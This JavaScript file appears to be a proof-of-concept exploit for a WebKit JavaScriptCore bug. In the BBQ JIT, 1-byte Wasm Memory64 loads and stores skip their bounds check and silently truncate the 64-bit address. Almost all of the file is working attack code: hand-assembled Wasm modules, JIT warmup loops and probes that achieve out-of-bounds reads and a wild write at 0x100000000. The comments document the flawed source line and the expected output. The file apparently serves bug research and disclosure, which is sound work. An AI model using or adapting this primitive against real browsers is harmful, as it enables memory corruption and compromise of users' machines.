// Run: /Users/jwalker/git/WebKit/WebKitBuild/ASan/bin/jsc --useWasmMemory64=true poc.js
// Expected:
//   BYPASS [i32.load8_s]: <value>   (OOB read succeeds, returns mem[0])
//   BYPASS [i32.load8_u]: <value>   (OOB read succeeds, returns mem[0])
//   BYPASS [i32.store8] : ASan BUS crash (wild write to 0x100000000)
//   i64.load8_s/u: SAFE (different JIT code path, branchAddPtr fires)
//   CONTROL [i32.load]:  SAFE (boundary=3, branchAddPtr fires)
//
// Bug: WasmBBQJIT64.h:116 — `if (m_info.memory(memoryIndex).isMemory64() && boundary)` is FALSE
// when boundary == 0 (1-byte ops, uoffset=0: boundary = 1 + 0 - 1 = 0).
// Falls through to zeroExtend32ToWord(), silently discarding upper 32 bits of the i64 address.
// Confirmed affected: i32.load8_s (0x2c), i32.load8_u (0x2d), i32.store8 (0x3a).
// Not affected in practice: i64.load8_s/u — those take a separate JIT code path.

function leb(n) {
    const out = [];
    do { let b = n & 0x7f; n >>>= 7; if (n) b |= 0x80; out.push(b); } while (n);
    return out;
}
function sec(id, data) { return [id, ...leb(data.length), ...data]; }

function buildLoad8Module(opcode, resultType) {
    const type_sec = sec(1, [0x01, 0x60, 0x01, 0x7e, 0x01, resultType]);
    const func_sec = sec(3, [0x01, 0x00]);
    const mem_sec  = sec(5, [0x01, 0x04, 0x01]); // Memory64 flag=0x04, min=1
    const exp_sec  = sec(7, [
        0x02,
        0x05, 0x70, 0x72, 0x6f, 0x62, 0x65, 0x00, 0x00,
        0x03, 0x6d, 0x65, 0x6d, 0x02, 0x00
    ]);
    const body = [0x00, 0x20, 0x00, opcode, 0x00, 0x00, 0x0b];
    const code_sec = sec(10, [0x01, ...leb(body.length), ...body]);
    return new Uint8Array([
        0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00,
        ...type_sec, ...func_sec, ...mem_sec, ...exp_sec, ...code_sec
    ]);
}

function buildStore8Module() {
    const type_sec = sec(1, [0x01, 0x60, 0x02, 0x7e, 0x7f, 0x00]);
    const func_sec = sec(3, [0x01, 0x00]);
    const mem_sec  = sec(5, [0x01, 0x04, 0x01]);
    const exp_sec  = sec(7, [
        0x02,
        0x04, 0x70, 0x6f, 0x6b, 0x65, 0x00, 0x00,
        0x03, 0x6d, 0x65, 0x6d, 0x02, 0x00
    ]);
    // local.get 0 (i64 addr), local.get 1 (i32 val), i32.store8 align=0 offset=0, end
    const body = [0x00, 0x20, 0x00, 0x20, 0x01, 0x3a, 0x00, 0x00, 0x0b];
    const code_sec = sec(10, [0x01, ...leb(body.length), ...body]);
    return new Uint8Array([
        0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00,
        ...type_sec, ...func_sec, ...mem_sec, ...exp_sec, ...code_sec
    ]);
}

const OOB_ADDR = 0x100000000n;
const WARMUP   = 10000;

// --- Test 1: i32.load8_s (opcode 0x2c) — BYPASS expected ---
{
    const inst = new WebAssembly.Instance(new WebAssembly.Module(buildLoad8Module(0x2c, 0x7f)));
    for (let i = 0; i < WARMUP; i++) inst.exports.probe(0n);
    try {
        const r = inst.exports.probe(OOB_ADDR);
        print("BYPASS [i32.load8_s]: probe(0x100000000n) =", r,
              "— ZExt32 truncated addr to 0, read mem[0] instead of throwing");
    } catch(e) { print("SAFE [i32.load8_s]:", e.message); }
}

// --- Test 2: i32.load8_u (opcode 0x2d) — BYPASS expected ---
{
    const inst = new WebAssembly.Instance(new WebAssembly.Module(buildLoad8Module(0x2d, 0x7f)));
    for (let i = 0; i < WARMUP; i++) inst.exports.probe(0n);
    try {
        const r = inst.exports.probe(OOB_ADDR);
        print("BYPASS [i32.load8_u]: probe(0x100000000n) =", r,
              "— ZExt32 truncated addr to 0, read mem[0]");
    } catch(e) { print("SAFE [i32.load8_u]:", e.message); }
}

// --- Test 3: i64.load8_s (opcode 0x30) — SAFE (different JIT path) ---
{
    const inst = new WebAssembly.Instance(new WebAssembly.Module(buildLoad8Module(0x30, 0x7e)));
    for (let i = 0; i < WARMUP; i++) inst.exports.probe(0n);
    try {
        const r = inst.exports.probe(OOB_ADDR);
        print("UNEXPECTED BYPASS [i64.load8_s]:", r);
    } catch(e) { print("SAFE [i64.load8_s]:", e.message, "(branchAddPtr fires on i64-result path)"); }
}

// --- Test 4: i32.store8 (opcode 0x3a) — ASan crash expected ---
// Run this last — it crashes the process.
{
    const inst = new WebAssembly.Instance(new WebAssembly.Module(buildStore8Module()));
    for (let i = 0; i < WARMUP; i++) inst.exports.poke(0n, i & 0xff);
    try {
        inst.exports.poke(OOB_ADDR, 0x414141);
        print("BYPASS [i32.store8]: poke(0x100000000n, 0x41) succeeded — wrote mem[0]");
    } catch(e) { print("SAFE [i32.store8]:", e.message); }
}

// --- Negative control: i32.load (boundary=3) — SAFE ---
{
    const type_sec = sec(1, [0x01, 0x60, 0x01, 0x7e, 0x01, 0x7f]);
    const func_sec = sec(3, [0x01, 0x00]);
    const mem_sec  = sec(5, [0x01, 0x04, 0x01]);
    const exp_sec  = sec(7, [
        0x02,
        0x05, 0x70, 0x72, 0x6f, 0x62, 0x65, 0x00, 0x00,
        0x03, 0x6d, 0x65, 0x6d, 0x02, 0x00
    ]);
    const body = [0x00, 0x20, 0x00, 0x28, 0x02, 0x00, 0x0b]; // i32.load align=2 offset=0
    const code_sec = sec(10, [0x01, ...leb(body.length), ...body]);
    const bytes = new Uint8Array([
        0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00,
        ...type_sec, ...func_sec, ...mem_sec, ...exp_sec, ...code_sec
    ]);
    const inst = new WebAssembly.Instance(new WebAssembly.Module(bytes));
    try { for (let i = 0; i < WARMUP; i++) inst.exports.probe(0n); } catch(e) {}
    try {
        const r = inst.exports.probe(OOB_ADDR);
        print("UNEXPECTED [i32.load control]: returned", r);
    } catch(e) { print("CONTROL [i32.load boundary=3]: correctly threw —", e.message); }
}
